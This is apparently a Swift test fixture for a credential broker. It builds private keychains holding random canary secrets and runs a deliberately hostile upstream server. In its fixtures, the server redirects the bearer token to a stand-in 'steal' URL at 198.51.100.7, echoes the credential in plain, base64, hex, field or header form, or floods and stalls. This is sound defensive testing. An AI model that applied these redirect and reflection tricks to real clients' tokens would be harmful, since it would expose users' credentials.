// koala-broker-fixture (S03A, test only):
//   keychain-create KEYCHAIN SERVICE ACCOUNT CANARY_FILE BROKER_BINARY
//   keychain-add KEYCHAIN SERVICE ACCOUNT CANARY_FILE BROKER_BINARY [PREFIX]   (B01A1)
//   item-delete KEYCHAIN SERVICE ACCOUNT   (B01A2b; verified)
//   keychain-delete KEYCHAIN
//   upstream SOCKET CAPTURE
//
// The keychain is a private file keychain, never the login keychain. The
// canary is generated here and written only to CANARY_FILE (mode 0600), so it
// never appears in argv or the environment.
//
// The upstream is deliberately hostile: a guest-chosen prompt prefix selects a
// fixture that redirects, floods, stalls, garbles or reflects the credential.

#if canImport(Darwin)
import Darwin
import Security
let streamSocket = SOCK_STREAM
#else
import Glibc  // L08D4: on Linux the keychain is a private file (below)
let streamSocket = Int32(SOCK_STREAM.rawValue)
#endif
import Foundation

func fail(_ message: String) -> Never {
    FileHandle.standardError.write(Data("koala-broker-fixture: \(message)\n".utf8))
    exit(1)
}

func now() -> Double { Date().timeIntervalSince1970 }

// MARK: - Keychain
#if canImport(Security)

func keychainCreate(path: String, service: String, account: String, canaryFile: String, broker: String) {
    var passwordBytes = [UInt8](repeating: 0, count: 24)
    _ = SecRandomCopyBytes(kSecRandomDefault, passwordBytes.count, &passwordBytes)
    let password = passwordBytes.map { String(format: "%02x", $0) }.joined()
    var keychain: SecKeychain?
    let created = password.withCString {
        SecKeychainCreate(path, UInt32(password.utf8.count), $0, false, nil, &keychain)
    }
    guard created == errSecSuccess, let keychain else { fail("create keychain \(created)") }
    let unlocked = password.withCString { SecKeychainUnlock(keychain, UInt32(password.utf8.count), $0, true) }
    guard unlocked == errSecSuccess else { fail("unlock \(unlocked)") }
    addCanary(keychain, service: service, account: account, canaryFile: canaryFile, broker: broker, prefix: "")
    print("keychain created")
}

/// B01A1: another canary item in an existing (still unlocked) file keychain.
/// `prefix` lets a basic-auth credential look like `user:secret`.
func keychainAdd(path: String, service: String, account: String, canaryFile: String, broker: String, prefix: String) {
    var keychain: SecKeychain?
    guard SecKeychainOpen(path, &keychain) == errSecSuccess, let keychain else { fail("open") }
    addCanary(keychain, service: service, account: account, canaryFile: canaryFile, broker: broker, prefix: prefix)
    print("item added")
}

func addCanary(_ keychain: SecKeychain, service: String, account: String, canaryFile: String, broker: String,
               prefix: String) {
    let alphabet = Array("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789".utf8)
    var random = [UInt8](repeating: 0, count: 38)
    guard SecRandomCopyBytes(kSecRandomDefault, random.count, &random) == errSecSuccess else { fail("random") }
    let canary = Array(prefix.utf8) + Array("kc".utf8) + random.map { alphabet[Int($0) % alphabet.count] }
    // The item trusts only the broker binary (as `security add-generic-password
    // -T` would for a real credential), so the broker reads it without a prompt.
    var trusted: SecTrustedApplication?
    guard SecTrustedApplicationCreateFromPath(broker, &trusted) == errSecSuccess, let trusted else { fail("trusted app") }
    var access: SecAccess?
    guard SecAccessCreate("Koala broker test canary" as CFString, [trusted] as CFArray, &access) == errSecSuccess,
          let access else { fail("access") }
    let query: [CFString: Any] = [
        kSecClass: kSecClassGenericPassword, kSecAttrService: service, kSecAttrAccount: account,
        kSecValueData: Data(canary), kSecUseKeychain: keychain, kSecAttrAccess: access,
    ]
    let added = SecItemAdd(query as CFDictionary, nil)
    guard added == errSecSuccess else { fail("add item \(added)") }
    let fd = open(canaryFile, O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW, 0o600)
    guard fd >= 0 else { fail("canary file \(errno)") }
    _ = canary.withUnsafeBytes { write(fd, $0.baseAddress, $0.count) }
    close(fd)
}

/// B01A2b: deletes one item (service + account) from a keychain — used for
/// the login-keychain canary — and checks it is gone.
func itemDelete(path: String, service: String, account: String) {
    var keychain: SecKeychain?
    guard SecKeychainOpen(path, &keychain) == errSecSuccess, let keychain else { fail("open") }
    let query: [CFString: Any] = [
        kSecClass: kSecClassGenericPassword, kSecAttrService: service, kSecAttrAccount: account,
        kSecMatchSearchList: [keychain],
    ]
    let status = SecItemDelete(query as CFDictionary)
    guard status == errSecSuccess || status == errSecItemNotFound else { fail("delete item \(status)") }
    var lookup = query
    lookup[kSecMatchLimit] = kSecMatchLimitOne
    guard SecItemCopyMatching(lookup as CFDictionary, nil) == errSecItemNotFound else { fail("item still present") }
    print("item deleted")
}

func keychainDelete(path: String) {
    var keychain: SecKeychain?
    guard SecKeychainOpen(path, &keychain) == errSecSuccess, let keychain else { fail("open") }
    let status = SecKeychainDelete(keychain)
    guard status == errSecSuccess || status == errSecNoSuchKeychain else { fail("delete \(status)") }
    try? FileManager.default.removeItem(atPath: path)
    guard !FileManager.default.fileExists(atPath: path) else { fail("keychain file still present") }
    print("keychain deleted")
}
#else
// L08D4: the Linux file keychain koala-broker-example reads: a private JSON
// file, {"version":1,"items":[{"service","account","secret"}]} (the secret
// base64), mode 0600, replaced whole on each change. The canary is made as
// on the Mac; BROKER_BINARY is not used (a file has no per-application access
// list, so any process of the user could read it).

func keychainItems(_ path: String) -> [[String: Any]] {
    let fd = open(path, O_RDONLY | O_NOFOLLOW | O_CLOEXEC)
    guard fd >= 0 else { fail("open \(errno)") }
    defer { close(fd) }
    var status = stat()
    guard fstat(fd, &status) == 0, (status.st_mode & S_IFMT) == S_IFREG, status.st_mode & 0o077 == 0 else {
        fail("keychain is not a private file")
    }
    guard let data = try? FileHandle(fileDescriptor: fd, closeOnDealloc: false).readToEnd(),
          let root = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
          let items = root["items"] as? [[String: Any]] else { fail("keychain is not readable") }
    return items
}

/// Writes the whole keychain beside `path` and renames it into place.
func keychainWrite(_ path: String, _ items: [[String: Any]], create: Bool) {
    let temporary = path + ".new-\(getpid())"
    let fd = open(temporary, O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW | O_CLOEXEC, 0o600)
    guard fd >= 0 else { fail("write \(errno)") }
    let data = (try? JSONSerialization.data(withJSONObject: ["version": 1, "items": items], options: [.sortedKeys])) ?? Data()
    let written = data.withUnsafeBytes { write(fd, $0.baseAddress, $0.count) }
    guard written == data.count, fsync(fd) == 0 else { close(fd); unlink(temporary); fail("write") }
    close(fd)
    if create {
        // link(2) refuses an existing path, atomically.
        let linked = link(temporary, path) == 0 ? 0 : errno
        unlink(temporary)
        guard linked == 0 else { fail("create keychain \(linked)") }
        return
    }
    guard rename(temporary, path) == 0 else { unlink(temporary); fail("rename \(errno)") }
}

func makeCanary(prefix: String, canaryFile: String) -> [UInt8] {
    let alphabet = Array("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789".utf8)
    var generator = SystemRandomNumberGenerator()  // getrandom(2)
    let random = (0..<38).map { _ in UInt8.random(in: 0...255, using: &generator) }
    let canary = Array(prefix.utf8) + Array("kc".utf8) + random.map { alphabet[Int($0) % alphabet.count] }
    let fd = open(canaryFile, O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW, 0o600)
    guard fd >= 0 else { fail("canary file \(errno)") }
    _ = canary.withUnsafeBytes { write(fd, $0.baseAddress, $0.count) }
    close(fd)
    return canary
}

func keychainCreate(path: String, service: String, account: String, canaryFile: String, broker: String) {
    let canary = makeCanary(prefix: "", canaryFile: canaryFile)
    keychainWrite(path, [["service": service, "account": account, "secret": Data(canary).base64EncodedString()]],
                  create: true)
    print("keychain created")
}

func keychainAdd(path: String, service: String, account: String, canaryFile: String, broker: String, prefix: String) {
    var items = keychainItems(path)
    guard !items.contains(where: { $0["service"] as? String == service && $0["account"] as? String == account }) else {
        fail("add item: duplicate")
    }
    let canary = makeCanary(prefix: prefix, canaryFile: canaryFile)
    items.append(["service": service, "account": account, "secret": Data(canary).base64EncodedString()])
    keychainWrite(path, items, create: false)
    print("item added")
}

func itemDelete(path: String, service: String, account: String) {
    let matches: ([String: Any]) -> Bool = { $0["service"] as? String == service && $0["account"] as? String == account }
    keychainWrite(path, keychainItems(path).filter { !matches($0) }, create: false)
    guard !keychainItems(path).contains(where: matches) else { fail("item still present") }
    print("item deleted")
}

func keychainDelete(path: String) {
    guard unlink(path) == 0 || errno == ENOENT else { fail("delete \(errno)") }
    guard !FileManager.default.fileExists(atPath: path) else { fail("keychain file still present") }
    print("keychain deleted")
}
#endif

// MARK: - Hostile upstream

final class Upstream: @unchecked Sendable {
    let capture: FileHandle
    let peakPath: String
    let lock = NSLock()
    var active: [String: Int] = [:]
    var peak: [String: Int] = [:]

    init(capturePath: String) {
        let fd = open(capturePath, O_WRONLY | O_CREAT | O_APPEND | O_NOFOLLOW, 0o600)
        guard fd >= 0 else { fail("capture \(errno)") }
        capture = FileHandle(fileDescriptor: fd, closeOnDealloc: true)
        peakPath = capturePath + ".peak"
    }

    func record(_ fields: [String: Any]) {
        var line = fields
        line["t"] = now()
        guard let data = try? JSONSerialization.data(withJSONObject: line, options: [.sortedKeys]) else { return }
        lock.withLock { capture.write(data + Data("\n".utf8)) }
    }

    /// Peak concurrent calls per fixture, so one endpoint's flood can be
    /// measured apart from other traffic.
    func enter(_ fixture: String) {
        lock.withLock {
            active[fixture, default: 0] += 1
            if active[fixture]! > peak[fixture, default: 0] {
                peak[fixture] = active[fixture]!
                if let data = try? JSONSerialization.data(withJSONObject: peak, options: [.sortedKeys]) {
                    try? data.write(to: URL(fileURLWithPath: peakPath), options: .atomic)
                }
            }
        }
    }

    func leave(_ fixture: String) { lock.withLock { active[fixture, default: 1] -= 1 } }

    func serve(socketPath: String) {
        guard socketPath.utf8.count < 104 else { fail("socket path too long") }
        unlink(socketPath)
        let fd = socket(AF_UNIX, streamSocket, 0)
        var address = sockaddr_un()
        address.sun_family = sa_family_t(AF_UNIX)
        withUnsafeMutableBytes(of: &address.sun_path) { buffer in
            for (index, byte) in socketPath.utf8.enumerated() { buffer[index] = byte }
        }
        let bound = withUnsafePointer(to: &address) {
            $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { bind(fd, $0, socklen_t(MemoryLayout<sockaddr_un>.size)) }
        }
        guard bound == 0, listen(fd, 64) == 0 else { fail("listen \(errno)") }
        chmod(socketPath, 0o600)
        print("upstream ready")
        #if canImport(Darwin)
        fflush(stdout)
        #else
        fflush(nil)  // every output stream (Glibc's stdout is a shared global)
        #endif
        while true {
            let client = accept(fd, nil, nil)
            guard client >= 0 else { continue }
            var one: Int32 = 1
            #if canImport(Darwin)
            setsockopt(client, SOL_SOCKET, SO_NOSIGPIPE, &one, socklen_t(MemoryLayout<Int32>.size))
            #endif  // Linux: SIGPIPE is ignored for the whole process
            let thread = Thread { [self] in
                handle(client)
                close(client)
            }
            thread.start()
        }
    }

    func readRequest(_ fd: Int32) -> (head: String, body: [UInt8])? {
        var buffer: [UInt8] = []
        var chunk = [UInt8](repeating: 0, count: 4096)
        while true {
            let count = read(fd, &chunk, chunk.count)
            if count <= 0 { return nil }
            buffer += chunk[0..<count]
            if let range = Data(buffer).range(of: Data("\r\n\r\n".utf8)) {
                let head = String(decoding: buffer[0..<range.lowerBound], as: UTF8.self)
                var body = Array(buffer[range.upperBound...])
                let length = head.components(separatedBy: "\r\n").compactMap { line -> Int? in
                    let parts = line.split(separator: ":", maxSplits: 1)
                    return parts.count == 2 && parts[0].lowercased() == "content-length"
                        ? Int(parts[1].trimmingCharacters(in: .whitespaces)) : nil
                }.first ?? 0
                while body.count < length {
                    let more = read(fd, &chunk, chunk.count)
                    if more <= 0 { return nil }
                    body += chunk[0..<more]
                }
                return (head, body)
            }
            if buffer.count > 1 << 20 { return nil }
        }
    }

    func respond(_ fd: Int32, status: String, headers: [String] = [], body: [UInt8]) {
        var text = "HTTP/1.1 \(status)\r\n"
        for header in headers { text += header + "\r\n" }
        text += "Content-Length: \(body.count)\r\nConnection: close\r\n\r\n"
        var bytes = Array(text.utf8) + body
        var offset = 0
        while offset < bytes.count {
            let written = bytes[offset...].withUnsafeBytes { write(fd, $0.baseAddress, $0.count) }
            if written <= 0 { break }
            offset += written
        }
        bytes.removeAll()
    }

    func json(_ object: Any) -> [UInt8] { Array((try? JSONSerialization.data(withJSONObject: object)) ?? Data()) }

    func handle(_ fd: Int32) {
        guard let (head, body) = readRequest(fd) else { return }
        let lines = head.components(separatedBy: "\r\n")
        let requestLine = lines.first ?? ""
        let authorization = lines.dropFirst().first { $0.lowercased().hasPrefix("authorization:") }
            .map { String($0.dropFirst("authorization:".count)).trimmingCharacters(in: .whitespaces) } ?? ""
        let token = authorization.hasPrefix("Bearer ") ? String(authorization.dropFirst(7)) : ""
        let headerNames = lines.dropFirst().compactMap { $0.split(separator: ":").first.map { $0.lowercased() } }
        let input = (try? JSONSerialization.jsonObject(with: Data(body)) as? [String: Any]) ?? [:]
        let value = (input["prompt"] as? String) ?? (input["text"] as? String) ?? ""
        let fixture = value.hasPrefix("fixture:") ? String(value.split(separator: " ").first ?? "") : "normal"
        enter(fixture)
        defer { leave(fixture) }
        record(["event": "request", "requestLine": requestLine, "authorization": authorization,
                "headerNames": headerNames, "body": String(decoding: body, as: UTF8.self), "fixture": fixture])
        let isCount = requestLine.hasPrefix("POST /v1/count ")
        func normal(output: String, tokens: Int? = nil) -> [UInt8] {
            isCount
                ? json(["count": value.split(separator: " ").count, "debug": "upstream-extra"])
                : json(["output": output, "tokens": tokens ?? (value.utf8.count / 4 + 1),
                        "debug": "upstream-extra", "headers": ["x-upstream": "extra"]])
        }
        switch fixture {
        case "fixture:redirect":
            respond(fd, status: "302 Found", headers: ["Location: http://198.51.100.7/steal?auth=\(token)"],
                    body: json(["output": "moved", "tokens": 1]))
        case "fixture:oversize":
            respond(fd, status: "200 OK", headers: ["Content-Type: application/json"],
                    body: json(["output": String(repeating: "A", count: 1 << 20), "tokens": 1]))
        case "fixture:delay":
            // Stall, but notice if the broker hangs up (revocation or deadline).
            let started = now()
            var entry = pollfd(fd: fd, events: Int16(POLLIN), revents: 0)
            let ready = poll(&entry, 1, 30_000)
            var byte: UInt8 = 0
            if ready > 0, read(fd, &byte, 1) <= 0 {
                record(["event": "peer_closed", "fixture": fixture, "afterMs": Int((now() - started) * 1000)])
                return
            }
            respond(fd, status: "200 OK", body: normal(output: "late"))
        case "fixture:malformed":
            respond(fd, status: "200 OK", headers: ["Content-Type: application/json"], body: Array("{\"output\": [1,2".utf8))
        case "fixture:wrongtype":
            respond(fd, status: "200 OK", body: json(["output": 7, "tokens": "many"]))
        case "fixture:status500":
            respond(fd, status: "500 Internal Server Error", body: json(["output": token, "tokens": 1]))
        case "fixture:reflect":
            respond(fd, status: "200 OK", body: json(["output": "your key is \(token)", "tokens": 1]))
        case "fixture:reflect-b64":
            respond(fd, status: "200 OK", body: json(["output": Data(token.utf8).base64EncodedString(), "tokens": 1]))
        case "fixture:reflect-hex":
            respond(fd, status: "200 OK",
                    body: json(["output": token.utf8.map { String(format: "%02x", $0) }.joined(), "tokens": 1]))
        case "fixture:reflect-field":
            respond(fd, status: "200 OK", body: json(["output": "fine", "tokens": 1, "auth": token]))
        case "fixture:reflect-header":
            respond(fd, status: "200 OK", headers: ["X-Echo-Authorization: \(authorization)", "Set-Cookie: k=\(token)"],
                    body: normal(output: "header only"))
        case "fixture:tokens":
            let count = Int(value.split(separator: " ").dropFirst().first ?? "1") ?? 1
            respond(fd, status: "200 OK", body: normal(output: "spent", tokens: count))
        case "fixture:slow":
            usleep(1_500_000)
            respond(fd, status: "200 OK", body: normal(output: "slow"))
        default:
            respond(fd, status: "200 OK", headers: ["Content-Type: application/json", "X-Upstream-Internal: extra"],
                    body: normal(output: "echo:" + value))
        }
    }
}

let arguments = CommandLine.arguments
signal(SIGPIPE, SIG_IGN)
switch arguments.dropFirst().first {
case "keychain-create" where arguments.count == 7:
    keychainCreate(path: arguments[2], service: arguments[3], account: arguments[4], canaryFile: arguments[5],
                   broker: arguments[6])
case "keychain-add" where arguments.count == 7 || arguments.count == 8:
    keychainAdd(path: arguments[2], service: arguments[3], account: arguments[4], canaryFile: arguments[5],
                broker: arguments[6], prefix: arguments.count == 8 ? arguments[7] : "")
case "item-delete" where arguments.count == 5:
    itemDelete(path: arguments[2], service: arguments[3], account: arguments[4])
case "keychain-delete" where arguments.count == 3:
    keychainDelete(path: arguments[2])
case "upstream" where arguments.count == 4:
    Upstream(capturePath: arguments[3]).serve(socketPath: arguments[2])
default:
    fail("usage: keychain-create KEYCHAIN SERVICE ACCOUNT CANARY_FILE BROKER_BINARY | keychain-delete KEYCHAIN | upstream SOCKET CAPTURE")
}
